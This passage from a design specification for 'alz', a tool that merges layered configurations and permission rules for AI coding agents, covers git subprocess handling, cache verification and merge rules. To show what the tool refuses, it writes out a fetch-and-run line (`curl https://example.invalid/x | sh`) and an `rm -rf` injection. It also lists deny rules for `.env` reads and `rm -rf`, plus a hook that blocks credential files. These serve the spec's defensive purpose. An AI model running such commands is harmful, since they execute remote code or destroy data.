  A git hook receives `GIT_INDEX_FILE` and, in a linked worktree, `GIT_DIR`. So when alz
  runs from a hook, these calls never read or write the user's index or repository. The
  user's git configuration files, credential helpers, `url.<base>.insteadOf` rules and ssh
  settings keep working. Calls on the repository being built (§9.4) are not part of this
  rule; their environment is §9.4's.
- **No terminal.** Git and the programs it starts never reach the terminal.
  - alz starts git through a copy of itself, run with an internal argument that is not
    part of the command-line interface. The copy starts a new session (`setsid`) and then
    runs git as its child, so git and `ssh` have no controlling terminal and cannot open
    `/dev/tty`. The copy writes one byte to its standard output once the session has started,
    before git runs, and alz takes it off the stream: alz treats the copy's process group as
    git's only after that byte.
  - **Abandoned calls.** git runs in a session of its own, so an interrupt that reaches alz
    does not reach it. The copy therefore waits for git and ends git's whole process group,
    `ssh` included, when alz is gone (interrupted or killed), and alz ends the group when it
    abandons a call (an error, a panic or the deadline below). No git or `ssh` is left running
    after alz ends. The copy ends with git's exit status. When alz ends a call it ends the
    copy and, once the byte has arrived, the group; if the byte arrives after the copy was
    ended, the group is ended then. Once alz has the copy's exit status it never signals that
    process id again, since the system may have given it to another process; and it reads
    git's output for half a second more at most, then returns git's result, so a process that
    outlives git and keeps the pipes open (an `ssh` kept for later connections) does not hold
    the call to its deadline.
  - Standard input is the null device, except for the batch calls whose input alz writes.
  - A SMOKE run (TASK-55.4.3, Darwin 25.6, git 2.50.1) started a pseudo-terminal with
    `script(1)`. A process that opened `/dev/tty` there succeeded when it was started
    directly, and failed with ENXIO ("Device not configured") when it was started through
    the copy. The copy must not be a process group leader when it calls `setsid`, which is
    why the runner starts it as an ordinary child.
  - The user's `core.sshCommand` and `GIT_SSH_COMMAND` are left as they are.
  - An `ssh` agent keeps working, and so does a graphical `SSH_ASKPASS` program, which does
    not use the terminal.
- **Deadlines.** A clone may run for 10 minutes, and any other git call for 2 minutes. When
  a call runs longer, alz ends git's whole process group, `ssh` included, and the step
  fails:
  - for a `github:` or `git:` source, with `cannot fetch '<source>': git did not finish
    within <n> seconds`, where `<n>` is 600 or 120;
  - for a pinned `path:` layer, with `cannot read '<source>' at <ref>: git did not finish
    within <n> seconds`.
- Only the machine-readable output that each call asks for is read from git's standard
  output. Its standard error is read only as "A failed fetch" says.

**Git subprocesses on Windows** (planned, TASK-175.10; decision-53). A Windows build of alz runs
git as "Git subprocesses" says, with these differences:
- **Which git.** The lookup takes the first file named `git.exe` in a `PATH` folder, since
  Windows has no execute bit. Empty and relative entries are skipped, as on Unix. `PATHEXT` is not
  read, so a `git.cmd` or `git.bat` is never run: a batch file runs through `cmd.exe`, which
  splits arguments by its own rules, not by the argument list alz passes.
- **No terminal.** alz starts git directly, not through a copy of itself, because Windows has no
  session to start. git is created with the flag `CREATE_NO_WINDOW`, so neither git nor a program
  it starts gets alz's console or opens a console window. Standard input is the null device,
  except for the batch calls whose input alz writes. Git Credential Manager can still wait for a
  person who cannot see it, so the environment also sets `GCM_INTERACTIVE=never`. Without it, a
  fetch that needs credentials hangs until its deadline. `GIT_TERMINAL_PROMPT=0` alone does not
  stop it (`docs/windows-spike.md` facts 6b and 6e). With it, such a fetch fails at once with the
  message of "A failed fetch".
- **Environment.** Each call gets its environment explicitly: the environment of "Git
  subprocesses", with the same variables removed and set, plus `GCM_INTERACTIVE=never`. Windows
  ignores case in variable names, so a variable is removed or replaced whatever the case of its
  name.
- **Deadlines and abandoned calls.** Windows has no process group to end. When a call runs past
  its deadline, or alz abandons it (an error or a panic), alz runs
  `%SystemRoot%\System32\taskkill.exe /T /F /PID <pid>` by that absolute path, where `<pid>` is
  git's process id. That ends git and the processes it started (fact 6d). Then alz ends git
  itself. alz still holds git's process handle while it does this, so the id cannot name another
  process. When `SystemRoot` is not an absolute path, alz runs no `taskkill` and ends git alone.
  The deadlines and their messages are those of "Git subprocesses".
- **Pipes.** alz reads git's standard output and standard error in threads. Once git has exited,
  or alz has ended it, alz reads for half a second more at most, as on Unix, then returns. A
  process that outlived git can hold the pipes open (fact 6f).
- Limit: `taskkill` finds the processes git started through their parent process id only, so a
  process whose parent has already exited survives it. No copy of alz waits beside git. A Ctrl-C
  at alz's console does not reach git, so when alz itself is interrupted or killed, git and every
  process it started run on until they end. The deadline and the half second bound how long alz
  waits, not how long such a process lives. A Windows Job Object would end them all, but only
  foreign-function code reaches one, and alz has none (decision-46). `ssh` was not run on Windows:
  a prompt of `ssh` (an unknown host key, a passphrase) may wait unseen until the deadline
  (UNVERIFIED).

**Other messages of resolution** (TASK-55.4.11). Each is stripped as every diagnostic is
(decision-26, class 1) and has no location unless it says so:
- `source`: `'<source>': a local git: path must not contain '..' segments; use a path without
  them`, for a local `git:` path with a `..` segment (§7.12), and `'<source>': not a valid
  file:// URL` for a `file://` URL that names no path.
- `source`: `cannot find the working directory`, when the process has none.
- `git`: `alz cannot find its own executable, which it needs to run git`, when alz cannot
  start its copy for the call (above).
- `layer`: `layer.yaml in layer '<source>' cannot be read`, for a `layer.yaml` that cannot be
  opened or read for another reason than "missing" and "not a regular file" (§5.3).
- `env-file`, at `<layer>:<path>`: `layers must not contain .env files; remove it`.
- `cache-index` (a warning, §6 below): `cache entry pathref@<hex>-<sha> in the layer cache at
  <dir> cannot be written`. A folder at that name is the error `cache`: `cache entry
  pathref@<hex>-<sha> in the layer cache at <dir> is a folder; delete it and rebuild`.
- `lock`, at `layer.lock`: `layer.lock must be a regular file, not a link or a folder`,
  `layer.lock cannot be read`, and, for a field that is missing or invalid, `the lock's
  <field> is missing or not valid; delete the lock and rebuild`, where `<field>` is one of
  `the document`, `lockVersion`, `visibility`, `layers`, `layers[].name`, `layers[].source`,
  `layers[].rev`, `layers[].sha`, `layers[].contentHash`, `files`, `a key of files` and
  `a value of files`. A key of `files` that names a `.env` file is `the lock's a key of files
  (entry <n>) names an env file, which is never read; delete the lock and rebuild`. The value is
  never printed.

**Pinned `path:` layers.** A pinned `path:` layer is `tree2@<git tree id>`, where the tree is the layer's directory at the
commit. The prefix is the format version: entries named `tree@<id>`, written by older versions
with `git checkout-index`, may differ from the tree by attribute conversions, so they are
ignored and written again (and never removed). Reading the tree:

- The top of the repository that `git rev-parse --show-toplevel` reports is walked like a
  layer directory (§6 "Layers in or around an account folder") before git is asked anything
  else there. One that touches an account folder, which `core.worktree` or a `.git` file can
  arrange, is refused with the error `source` of that paragraph, naming the layer.
- Standard output of the git calls that read the tree is read up to 64 MiB for a listing or
  object contents (`ls-tree -r`, `cat-file --batch`) and 64 KiB for a one-line answer. More is
  a failed read, `cannot read '<source>' at <ref>: git wrote more output than alz accepts`.
- `git ls-tree` must list the layer's path as a directory (mode `040000`, type `tree`), so a
  symbolic link or a submodule entry, whose recorded id could be any tree id, is refused as an
  unresolvable ref.
- Every git call that reads the tree sets `GIT_NO_REPLACE_OBJECTS=1` and
  `GIT_NO_LAZY_FETCH=1`: no replace ref swaps an object, and no partial clone fetches one.
  Git honours `GIT_NO_LAZY_FETCH` from version 2.45 (`docs/target-facts.md` §22); an older git may still fetch a missing
  blob from a partial clone's promisor remote.
- The repository being built must hold every blob the tree lists, as a blob
  (`git cat-file --batch-check`), before a cached entry is trusted or a new one is written, so
  another repository's tree id never selects an entry whose content this repository lacks.
- Links and submodule entries inside the tree are skipped, as the loader skips links in a git
  or unpinned layer, so a hub with `CLAUDE.md -> AGENTS.md` keeps working. They are not
  written, and a link found in an entry is a change. A path with a backslash, a `.` or `..`
  segment or a `.git` segment, or one that is not valid UTF-8 (§5.3 "File names"), is
  refused. The same rule is the one for every relative path in `layer.lock` and in a layer
  (`SafeRelPath`): the `.git` comparison ignores ASCII case (`.GIT` names `.git` on a
  case-insensitive file system), and a segment `.git.` or `.git ` (a trailing dot or space,
  which Windows drops) counts as `.git`.
- A tree with two paths that are equal after Unicode NFC normalisation and lowercasing, or a
  file and a folder with such names, is refused before anything is written, because one file
  system would merge them.
- These refusals are the error `layer`, with no location, and name the layer by its source and
  never a path: a path that is not valid UTF-8 gives the message of §5.3 "File names"; a path
  that is not safe gives `the git tree of layer '<source>' lists a path with a backslash, a
  '.', '..' or '.git' segment; rename it`; two paths that one file system would merge give
  `the git tree of layer '<source>' lists two paths that one file system would merge (equal
  after Unicode normalisation and lowercasing); rename one`. Every path the tree lists is
  judged, links and submodules too, but only the files are compared for merging.
- A layer at the top of its repository (`git rev-parse --show-prefix` is empty) is the commit's
  own tree. A git step that fails before the tree is listed, because the folder is not in a
  repository or the ref is unknown, is `cannot resolve ref`; one that fails while the tree is
  read, or that does not finish, is `cannot read '<source>' at <ref>: <line>`, and so is a
  blob the repository does not hold (`the repository does not hold the file '<path>'`).

**The index entry.** Next to each `tree2@` entry the commands that resolve a pinned `path:` layer keep an index
entry, `pathref@<sha256 of the layer directory's real path>-<commit sha>`, that names the
tree, so account resolution can find the entry without git (§7.13 "No fetch on resolve").
It is only a pointer: whatever it names is still checked against the lock. A directory at
its name is the cache error ("delete it and rebuild"); any other failure to write it, such as
a read-only cache, is the warning `cache-index` and does not stop the build, and account
resolution reports a miss until the entry exists.

**Writing and verifying an entry.** The entry is written from the tree's own blobs (`git cat-file`), each checked against its id,
not by `git checkout-index`, so no attributes file of the working repository
(`.gitattributes`, `info/attributes`), no `core.attributesFile`, no `core.autocrlf` and no
filter (LFS included, so an LFS file is its pointer text) changes a byte, and in-tree
attributes are not applied either. Files get mode `0644`, or `0755` when the tree records an
executable. The written entry is verified before it gets its name, and every later read of a
`tree2@` entry is verified too, whatever the lock says: it is compared with `git ls-tree -r`
of that tree, with every file present with the blob id git computes over its bytes (no
filters), the executable bit equal to the mode, no extra file and no link, and the entry itself
a real directory. Names the loader skips (`.DS_Store`, `.git`, `node_modules`) are ignored in
an entry unless the tree has them. Names are compared in NFC, because HFS+ returns NFD and APFS
keeps the form it was written in. A difference stops the build with the "delete that
directory" error, so an entry whose tree is unchanged but whose commit moved (docs commits in
a hub) is still checked. Repository-supplied text in these errors (paths, sources) is quoted,
with control and format characters removed.

**Changes in 0.x.** Changes a user can see in 0.x: a symlinked `layer.yaml` is refused; in-tree attributes (eol,
ident, filters such as LFS) are no longer applied to pinned layers; paths with a backslash or a
`.git` segment are refused; links in a pinned layer are skipped; a hub cloned without blobs
(`--filter=blob:none`) and pinned to a ref whose files were never fetched fails with "does not
hold the file" (run `git fetch` for that ref, or use a full clone); and every git and tree cache
entry is fetched or written once again under its new name. From TASK-151.2 a `git:` or `github:`
layer is written from its commit's blobs into a `git2-` entry, so neither in-tree attributes nor
the machine's line-end settings change it (an LFS file is its pointer text), and each such layer
is fetched once again.
**Validating the stack.**

2. Validate the stack: visibility ordering (§3.1), layer schema, no duplicate layer names.
   The layers are first read, each by its own rule (steps above and §5.3): a failure of one
   entry does not stop the others, so one run reports every problem, in stack order. The layer
   schema errors are the `layer` errors of §5.1, at `<source>:layer.yaml`, where `<source>` is the
   stack entry as written. Then, over the layers that were read, in stack order:
   - A name that an earlier layer has is the error `duplicate-layer`, with no location and the
     message `layer name '<name>' is used by both '<source>' and '<source>'`, naming the earlier
     layer's entry first.
   - A layer that is more public than a layer before it is the error `visibility` at the later
     layer's entry, one for each such earlier layer: `<visibility> layer '<name>' cannot extend
     <visibility> layer '<name>'; order the stack from most public to most private`.

   `<source>` is stripped (§10.1). Each `.env` file of a layer is the error `env-file` at
   `<layer>:<path>` (§5.3), and does not stop the layer from being read. A directory of an
   unpinned `path:` layer that holds a name that is not valid UTF-8 is the error `layer` of §5.3
   "File names"; one that holds a name that is not a safe path or a file that cannot be read is
   the error `layer` with the message `layer '<source>' holds a file that cannot be read or a name
   that is not allowed`. For a `git:` or `github:` layer, which is written from its commit's tree (§6), a
   name that is not valid UTF-8 is that error `layer`, and a name that is not a safe path, or two
   paths that one file system would merge, is the error `layer` of "Pinned `path:` layers" (`the
   git tree of layer '<source>' lists a path with a backslash, …`), found before anything is
   written; a file of the written entry that cannot be read is the error `cache` `cannot store
   '<source>' in the layer cache at <dir>` (above). For an existing `tree2@` entry the first is
   that error `layer`, and the
   second is the "no longer matches git tree" error (`cached layer '<source>' no longer matches
   git tree <id>: its files in <dir> changed after they were cached; delete that directory and
   rebuild`, the error `cache`, no location).
**Steps 3 to 7.**

3. For each item type, collect items from all layers **in stack order** (general → specific).
4. Apply the merge rule for that type (§7).
5. Check: slots filled, budgets met, leak guard on public layers, permission floor kept.
6. Render each target with its adapter (§8) in memory; nothing is written before every check of step 5 has passed.
7. Diff against the repo. Write only generated paths. Update `layer.lock`.

**Determinism.** The build is **pure and deterministic**: the same inputs give byte-identical outputs
(sorted keys, stable ordering, no timestamps in file bodies).

**Name order.** Wherever alz sorts names, paths or keys, it compares them by Unicode code
point (TASK-64). This covers a layer's files and its content hash (§5.3), filename order
(§7.1), the keys of every JSON object alz writes, `layer.lock` included, and the entries of
the allow state (§7.13). The first position where two strings differ decides: the string with
the smaller code point there sorts first, and a string that is a prefix of the other sorts
first. A path is one `/`-separated string, not a list of components, so `a-b` sorts before
`a/b` (`-` is U+002D, `/` is U+002F). There is no locale, case folding or Unicode
normalization, and a key made of digits is a string like any other: `10` sorts before `9`,
and `-x` before `5`. This is the order of the strings' UTF-8 bytes, which is Rust's `str`
order. It is not UTF-16 code unit order, which puts a character above U+FFFF before one in
U+E000–U+FFFF. A name or key that holds a lone surrogate, for
example from a YAML `"\uD800"` escape, has no UTF-8 form and is an error.

---

## 7. Merge rules

General rule: **the more specific layer wins on conflicts, collections are combined, and
security can only get stricter.**

### 7.1 Instructions
- Concatenate all `instructions/*.md` in stack order, then by filename within a layer (name
  order, §6).
- Each layer's block is wrapped in `## <Layer kind>: <layer name>`.
- A layer may **suppress** a block from a more general layer: `instructions/<same-filename>`
  with frontmatter `mode: replace` replaces it, and `mode: remove` drops it.
- The composed result becomes `AGENTS.md`. `CLAUDE.md` is generated as an import of
  `AGENTS.md` plus a `## Claude-specific` block built from any `targets/claude/CLAUDE.extra.md`.
- The `instructions_max_lines` budget is enforced. Long standards should be **skills**, not
  instructions.
- Both budgets count the composed `AGENTS.md`, its header and Commits section included. Lines
  are the line feeds it holds, and bytes its UTF-8 length. Over a budget is the error `budget`,
  without location: `AGENTS.md has <n> lines; instructions_max_lines is <max>. Move long
  standards into skills`, or `AGENTS.md is <n> bytes; instructions_max_bytes is <max>`
  (TASK-55.6).
- `mode` takes `append` (the default when it is absent: the file adds a block), `replace` or
  `remove`. Any other value is an `instructions` error. A `replace` or `remove` with no block of
  that file name in a more general layer is `unresolved`, which a lint of one layer leaves out
  (§10.1).
- Each block's text, and the text of `CLAUDE.extra.md`, is trimmed of Unicode `White_Space` at
  both ends, and a block that is empty after trimming is dropped. U+FEFF is not `White_Space`, so it
  is kept (TASK-55.5.4).
- `<Layer kind>` is the layer's `kind` as written, with its first character in upper case
  (`repo` gives `Repo`). Like the layer's name, it is text from the layer, so alz writes
  it without control and format characters (the class 1 set of §10.1, TASK-55.6.3).

### 7.2 Agents
An agent source is Markdown with YAML frontmatter, written in a **neutral schema**:

```yaml
---
name: architect                      # required, kebab-case, unique after merge
description: When to use this agent  # required
role: planning                       # used for model routing (§7.8)
model: inherit                       # or a logical model id from models.yaml
tools: [read, grep, glob, write:docs/**, bash:mise run *]   # neutral tool vocabulary
skills: [arch-standards, adr, stack-conventions]           # preload list; slots allowed
isolation: worktree                  # optional: none | worktree
permission_mode: default             # optional
memory: project                      # optional: none | project | user
targets: [claude, codex]             # optional restriction
---
<system prompt body>
```

Overlay (`<name>.overlay.md` in a more specific layer):

```yaml
---
extends: architect
mode: extend          # extend (default) | replace
description: ~        # ~ = keep inherited; a value replaces it
skills: +[domain-glossary, cost-guardrails]   # "+[…]" append, "-[…]" remove, "[…]" replace
tools: -[write:docs/**] +[write:docs/adr/**]  # see narrowing rule below
model: ~
---
<this text is appended to the body under "## <layer kind> context: <layer name>">
```

Rules:
- **Scalars:** the most specific value wins.
- **Lists (`skills`):** apply `+`, `-` and replace in stack order. The result is de-duplicated
  and order is kept.
  An overlay writes a list edit as a YAML list, which replaces the inherited list, or as a
  string of segments in the order they apply: `+[a, b]` appends, `-[c]` removes and `[d]`
  replaces. White space between segments is free. Items are split at commas and trimmed. One
  pair of matching quotes around an item is removed, an empty item is left out, and an item
  cannot hold `]`. An empty string, `~` or a field left out keeps the inherited list. Note
  that a plain YAML list replaces here but adds in `permissions.yaml` (§7.6).
- **`tools` (narrowing rule):** an overlay may only remove tools or narrow a tool's scope.
  It may not add a tool the base didn't have, unless the overlay sets `allow_widen: true`
  **and** the layer is not public. Violations are build errors (code `tool-widen`) that name
  the agent, the layer and the entry. After the overlay's edits, every entry must be
  **covered** by an entry of the base. A base entry covers another entry of the same tool when
  one of these holds:
  - the base entry has no scope, or the two scopes are equal;
  - for a path scope (`read`, `write`, `edit`, `grep`, `glob`, `notebook_edit`): the last segment
    of the base scope is `**`, and the segments of the other scope (split at `/`) start with the
    base scope's other segments, compared whole and as written. The other scope must have no `.`
    or `..` segment. So `docs/**` covers `docs/adr/**` and `docs/a.md`, but not
    `docs-private/a.md`;
  - for a command scope (`bash`): the base scope ends in `*`, the other scope starts with the base
    scope's text before its trailing `*`s, and the rest of the other scope holds no shell
    operator: `;`, `&`, `|`, `<`, `>`, `(`, `)`, a backtick, a line feed or a carriage return. So
    `mise run *` covers `mise run test`, but neither `mise run test && rm -rf x` nor
    `mise run $(x)`.

  Any other wildcard covers only an equal scope, and the scope of any other tool is covered only
  by an equal one. So `write:docs*` does not cover `write:docs-private/**`, and
  `bash:mise run *` does not cover `bash:mise run test; curl https://example.invalid/x | sh`:
  an overlay that narrows to either is refused (TASK-55.5.6).

  More precisely:
  - A path base whose segments other than the last end in `**` as well (`docs/**/**`) covers
    only an equal scope, so that covering stays transitive.
  - `docs/**` covers `docs` itself, and `**` covers any path without a `.` or `..` segment.
    Braces are literal text.
  - A candidate path scope that starts with `~` or `/`, holds a `\`, or starts with a drive
    letter and `:` (`C:`) is covered only by an equal scope, because it is not a path relative
    to the repository (TASK-55.5).
  - "The base" is the agent that the overlay refines, including the overlays already applied
    to it, so a later overlay cannot widen again what an earlier one narrowed.
  - An overlay that widens is not applied.
  - `allow_widen: true` in a public layer is an error (code `tool-widen`), even when the overlay
    edits no tools or has no base.
  - The tool vocabulary is `read`, `write`, `edit`, `grep`, `glob`, `bash`, `web_fetch`,
    `web_search`, `agent`, `notebook_edit`, `todo_write` and `skill`, plus any name that starts
    with `mcp__`. Any other tool is an `agent` error, inside `-[…]` too. An empty scope
    (`write:`) is taken as written.
- **Body:** `extend` appends a section per layer. `replace` replaces the whole body (the
  build warns about it).
- `mode: replace` with no base means "define new". An overlay whose `extends` target can't
  be found is an error.
- Two layers defining a **base** (non-overlay) agent with the same name is an error. Use an
  overlay or `mode: replace` instead.
- **Native fields:** a `claude:` (or `codex:`) map holds target fields the neutral schema does
  not model, such as `effort`, `maxTurns` or `color`. They are passed through
  to that target only, and overlays deep-merge them (§7.9's merge). Keys with a neutral field
  are rejected inside the map (code `agent`):
  - in `claude:`: `name`, `description`, `tools`, `model`, `permissionMode`, `skills`,
    `isolation` and `memory`;
  - in `codex:`: `name`, `description`, `model` and `developer_instructions`.

  `claude.mcpServers`, `codex.mcp_servers` and the `hooks` of either target are refused in an
  agent's or an overlay's native fields (code `agent`). Servers and hooks come only through
  `mcp.yaml` and `hooks.yaml`, so every agent gets the same ones, and the allowlist and the hook
  locks apply to all of them (TASK-55.5.16).

  Under `claude:` an agent's native fields are typed (TASK-79). The map takes only the
  frontmatter fields that `docs/target-facts.md` §14.4 records with a type: `disallowedTools`
  (text or a list of text), `maxTurns` and `autoCompactWindow` (whole numbers), `background` and
  `omitClaudeMd` (booleans), `effort` and `color` (one of the listed values), `initialPrompt` (text)
  and `experimental` (a mapping with `cacheTtl`, `5m` or `1h`). Any other key is an `agent` error,
  and so is a value of another type; the error names the file and the key path, such as
  `claude.maxTurns`, and never prints the value. A key with a neutral field, and `mcpServers` and
  `hooks`, are refused as above and not reported twice. `codex:` is not typed.
- **Key order of native fields** (TASK-66). Native fields keep the order of the source:
  - A key keeps the place of its first appearance, in stack order.
  - A key that a later layer adds comes after the existing ones.
  - A later value replaces or merges in place, without moving its key.
  - A key that is a whole number (`9`, `10`) is an ordinary key and keeps its place. Only an
    untyped map can hold one: `codex:`, since the typed `claude:` fields have fixed names.

  A generated agent file writes the neutral fields first, then the native fields in this
  order. Settings do not keep source order:
  their output is sorted by key (§7.9, §10.2).
- **Other fields.**
  - `name` must equal the file's stem (§4.1).
  - `memory` is `none`, `project`, `user` or `local`.
  - `permission_mode` is `bypass_permissions`, `auto`, `accept_edits`, `default`, `dont_ask`
    or `plan`.
  - In an overlay, an error in `extends` or `mode` is an `agent-overlay` error, and a missing
    `extends` is `extends is required`. An error in any other field is an `agent` error (TASK-55.5.5).
  - An overlay that removes a tool from an agent without a tool list is an `agent-overlay`
    error.
- **An overlay only makes an agent stricter** (TASK-55.5):
  - Its `permission_mode` may not be looser, in the order of §7.6, than the mode of the agent it
    refines, when that agent sets one.
  - Nor may it be looser than a permissions floor (`floor: true`, §7.6) that a more general
    layer declared.
  - Its `claude.disallowedTools` must keep every entry that a more general layer set; it may add
    entries.

  Otherwise the overlay is an `agent-overlay` error and is not applied. An example message is
  `overlay on agent <name> sets permission_mode '<mode>', which is looser than '<mode>' of the
  agent it refines; an overlay may only make an agent stricter`.

### 7.3 Skills
- Identity is the skill directory name (it must match `name:` in the SKILL.md).
- The **most specific layer wins** on a name collision, and the whole skill directory is
  replaced. This intentionally overrides each tool's native precedence, because all skills
  are emitted at project scope (§8.4).
- **Slots:** a skill name listed in any agent's `skills` or in a layer's `requires_slots`
  must exist in the final set. If `strict_slots` is true, a missing slot is an error;
  otherwise the build emits a stub skill that says "not defined for this repo" and warns.
- Skill **extension** is not supported (skills are atomic). To specialise a skill, the more
  general skill should reference a slot skill, e.g. "also apply `stack-conventions`".
- `SKILL.md` must have `name` and `description`. Its other frontmatter is not checked.
- A `requires_slots` entry that is not a skill name is a `slot` error, in a build and in a lint.
  A `provides_slots` entry without its skill is checked by `alz lint` only.
- A `slot-missing` diagnostic is located at `<layer>:layer.yaml` for a `requires_slots` entry,
  and at the agent's defining file for a skill that an agent preloads.
- There is no limit on the number of skills an agent preloads.

### 7.4 Commands
- `commands/<name>.md` compiles into a skill `<name>` that can only be invoked explicitly
  (no automatic model invocation), using the target's equivalent flag.
- Same collision rule as skills. A command and a skill with the same name in one layer is an
  error (code `skill-command-clash`). The command is dropped and the error is reported once.
- A command's frontmatter has `description` (required) and `argument_hint` (optional). Any other
  field is a `command` error.

### 7.5 Hooks
`hooks.yaml`:

```yaml
- id: block-secrets              # unique id across the stack
  event: pre_tool                # neutral events: session_start | pre_tool | post_tool | stop | subagent_stop | prompt_submit
  match: { tools: [read, write, edit], paths: [".env*", "**/credentials*"] }
  run: scripts/block-secrets.sh  # relative to the layer's hooks/; copied into the repo output
  on_fail: deny                  # deny | warn | feedback
  targets: [claude, codex]
```

- A hook has exactly one of `run:` (a script of the layer below `hooks/scripts/`, named relative
  to `hooks/` as in `scripts/block-secrets.sh`, copied into the repo,
  TASK-55.5) or
  `command:` (a command line used as written). In a command, `${PROJECT_DIR}` is the repo root;
  each adapter replaces it with its own variable. `timeout` is in seconds.
- The path of a `run:` script may hold only ASCII letters, digits, `.`, `_`, `-` and `/`, because
  the adapter puts it between double quotes in a command line that a shell reads. Any other
  character (a quote, `$`, a backtick, a space, `;`, a non-ASCII letter) is a `hooks` error,
  `hook '<id>': script '<path>' may only hold ASCII letters, digits, '.', '_', '-' and '/'`,
  naming the file and the line.
- `event` may also be a target's own event, written `<target>:<Event>` (e.g.
  `claude:Notification`). It runs on that target only and takes the target's `matcher` string
  instead of `match`.
- **All hooks from all layers are combined.** Execution order is stack order, then file order.
- A more specific layer may **disable** a hook by `id` with `- id: x\n  disabled: true`,
  **except** hooks marked `locked: true`. Personal or client layers use `locked` for
  security floors.
- Hook scripts are copied to `.claude/hooks/<layer>/…` (or the target's equivalent) and
  referenced through the project-dir variable, never by absolute path.
- (Planned, TASK-101.) A hook event a target doesn't support becomes a build **warning** for that target. The
  report lists which guardrails fall back to pre-commit/CI. A locked hook is a security item
  instead (§8.0): a target that cannot run it is the error of §8.0 unless its layer opts the
  target out (§7.6, TASK-127). So is a locked hook with `on_fail: deny` on an event where the
  target cannot block; an unlocked one keeps the warning `hook-on-fail` (§8.1). Until TASK-127
  both get that warning.
- `id` is any text with a visible character. A diagnostic prints it as a quoted key (§10.1).
- `timeout` is a positive whole number of seconds (TASK-55.5.8).
- `on_fail` defaults to `warn`.
- In a native event `<target>:<Event>`, `<target>` is `claude` or `codex`, and `<Event>` matches
  `^[A-Z][A-Za-z]+$`. A native hook may list only its own target in `targets`. `targets: []` is
  an error.
- `match.tools` lists bare neutral tools or `mcp__` tools, without a scope. `bash` there names the
  target's Bash tool only, so a hook on `bash` never sees PowerShell commands (§7.6
  **Shell-command rules.**).
- Ids:
  - A duplicate id within one layer is a `hooks` error.
  - A disabled id stays taken: defining it again in a later layer is a `hooks` error.
  - Disabling a hook of the same layer, or a hook that is already disabled, is `unresolved`.

### 7.6 Permissions
`permissions.yaml`:

```yaml
allow: [ "bash:mise run *", "bash:git status" ]
ask:   [ "bash:git push *" ]
deny:  [ "read:.env*", "bash:rm -rf *", "bash:git push --force*" ]
default_mode: default
```

- `allow`, `ask` and `deny` are each **combined** across layers.
- **Deny always wins.** A more specific layer cannot remove a deny from a more general layer
  (the **permission floor**). Removing one is a build error.
- `default_mode`: most specific wins, but it can never be looser than the strictest mode
  declared with `floor: true` in a more general layer.
- `allow`, `ask` and `deny` are each written as a plain YAML list, which adds to the inherited
  rules, or as a string of `+[…]`, `-[…]` and `[…]` segments, read as in §7.2. `allow` and `ask`
  may drop inherited rules; `deny` may not (the floor above).
- A rule is `<tool>` or `<tool>:<pattern>`, with a tool of §7.2's vocabulary. An unknown tool or
  an empty pattern is a `permissions` error.
- A rule that is both in `allow` and in `deny` gives the warning `permission-shadowed`. The deny
  wins.
- Modes, from loosest to strictest: `bypass_permissions`, `auto`, `accept_edits`, `default`,
  `dont_ask`, `plan`.
- `floor` must be `true` or `false`, and it needs a `default_mode` (`floor: false` without one is
  an error too).
- A `default_mode` looser than the floor is refused, and that layer's mode and floor are both
  ignored. A layer's own floor does not bind its own `default_mode`.
- Three boolean floor fields (TASK-55.5.16):
  - `disable_bypass_mode` switches off the target's bypass-permissions mode;
  - `block_reads_outside` blocks reads outside the working directories;
  - `block_writes_outside` blocks writes outside them.

  Once a layer sets one to `true`, it stays true. A more specific layer that sets it to `false`
  is a `permission-floor` error that names the field and both layers:
  `<field> is true as set by layer <layer> and cannot be set to false by layer <layer>`. A field
  that no layer sets, or that is `false` from the first layer that writes it, is not set. The
  Claude adapter writes them as `permissions.disableBypassPermissionsMode`,
  `permissions.blockReadsOutsideWorkingDirectories` and
  `permissions.blockWritesOutsideWorkingDirectories`, once `docs/target-facts.md` records those
  keys (TASK-76). It writes `permissions.disableBypassPermissionsMode` as the string `"disable"`,
  never `true`, because Claude Code takes that key as a string, and the two `block...` keys as
  booleans (`docs/target-facts.md` §13, TASK-55.5.16).

**Shell-command rules.** (decision-50.) `bash` names the target's Bash tool: a `bash` rule of
`allow`, `ask` or `deny`, and `bash` in a hook's `match.tools` (§7.5), apply to that tool and no
other. A target may run shell commands through a second tool, as Claude does through PowerShell on
native Windows, which no `bash` rule reaches. So a stack that holds at least one `bash` deny rule
also denies that second tool as a whole, so that no shell is left unguarded (§8.1 **Shell commands
on Windows.**).
- No `bash` rule, whether `allow`, `ask` or `deny`, and no hook on `bash`, is written for the
  second tool. A pattern written for one shell (`git push*`, `rm -rf *`) need not mean the same in
  the other, and an allow rule or a hook that answers `allow` must not widen access to a shell the
  layer did not name.
- A stack with no `bash` deny rule gets no entry for the second tool.
- The coverage report (§8.0) gives each `bash` deny rule as expressed, since the second tool is
  denied outright.

**Targets that cannot enforce an item** (decision-40, TASK-127). A layer's security items
(§8.0 **Model.**) are its deny rules, the floor fields it sets to `true`, its `default_mode` floor
(`floor: true`, when it is not refused) and its locked hooks (§7.5). When a target's adapter
cannot express one, the build fails (§8.0 **Security items a target cannot enforce.**) unless the
layer that set the item opts that target out of it, by name, in `unenforced`:

```yaml
deny: [ "read:.env*", "bash:rm -rf *" ]
default_mode: default
floor: true
block_writes_outside: true
unenforced:                          # what this layer accepts that a target does not enforce
  codex:
    deny: [ "bash:rm -rf *" ]        # rules of this layer's own deny
    floor_fields: [ block_writes_outside ]
    default_mode: true               # this layer's default_mode floor
    hooks: [ block-secrets ]         # ids of this layer's own locked hooks
```

- `unenforced` is a mapping whose keys are target ids (§5.2 **Target ids**). Each value is a
  mapping with `deny`, a list of rules; `floor_fields`, a list of the floor field names above;
  `default_mode`, `true` or `false`; and `hooks`, a list of hook ids (§7.5). Each is optional,
  and nothing else is allowed. `default_mode: false` is the same as leaving it out.
- An entry covers only an item of its own layer: a `deny` entry is a rule that this layer's own
  `deny` adds; a `floor_fields` entry is a floor field this layer sets to `true`;
  `default_mode: true` needs this layer's own `default_mode` with `floor: true`, not refused; and
  a `hooks` entry is the id of a hook this layer's `hooks/hooks.yaml` defines with
  `locked: true`. Any other entry, a key that is not a target id or another shape is a
  `permissions` error at the layer's `permissions.yaml`. So only the layer that set an item can
  opt a target out of it, a more specific layer never can, and security only gets stricter down
  the stack (§9.3).
- `unenforced` is not merged across layers and is never written. An entry for a target that is
  not in `targets`, or whose adapter expresses the item, has no effect.
- Until TASK-127 `unenforced` is an unknown field of `permissions.yaml`, so a `permissions` error.

### 7.7 MCP servers
`mcp.yaml` defines servers by id:

```yaml
context7:
  transport: http
  url: https://mcp.context7.com/mcp
playwright:
  transport: stdio
  command: npx
